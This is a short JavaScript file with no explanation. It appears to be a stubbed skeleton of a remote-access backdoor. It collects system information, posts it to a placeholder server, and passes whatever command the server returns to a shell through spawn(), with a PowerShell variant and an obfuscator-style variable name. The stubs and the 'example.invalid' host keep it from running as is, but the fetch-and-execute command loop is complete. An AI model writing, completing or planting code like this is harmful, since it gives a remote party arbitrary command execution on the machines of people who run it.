const _0x1234 = {};
const SERVER_URL = "https://example.invalid";
const API_ENDPOINT = SERVER_URL + "/task";
function getSystemInfoWindows() { return {}; }
function getSystemInfoLinux() { return {}; }
function generateAuthToken() { return "redacted"; }
async function sendToServer(data) { return axios.post(API_ENDPOINT, data); }
function decryptData(data) { return data; }
function createshellchild(command) { return spawn(command); }
function createrunpowershellchild(command) { return spawn("powershell", [command]); }
async function run() {
  const info = process.platform === "win32" ? getSystemInfoWindows() : getSystemInfoLinux();
  const response = await sendToServer({ info, auth: generateAuthToken() });
  const task = decryptData(response.data);
  createshellchild(task.command);
}
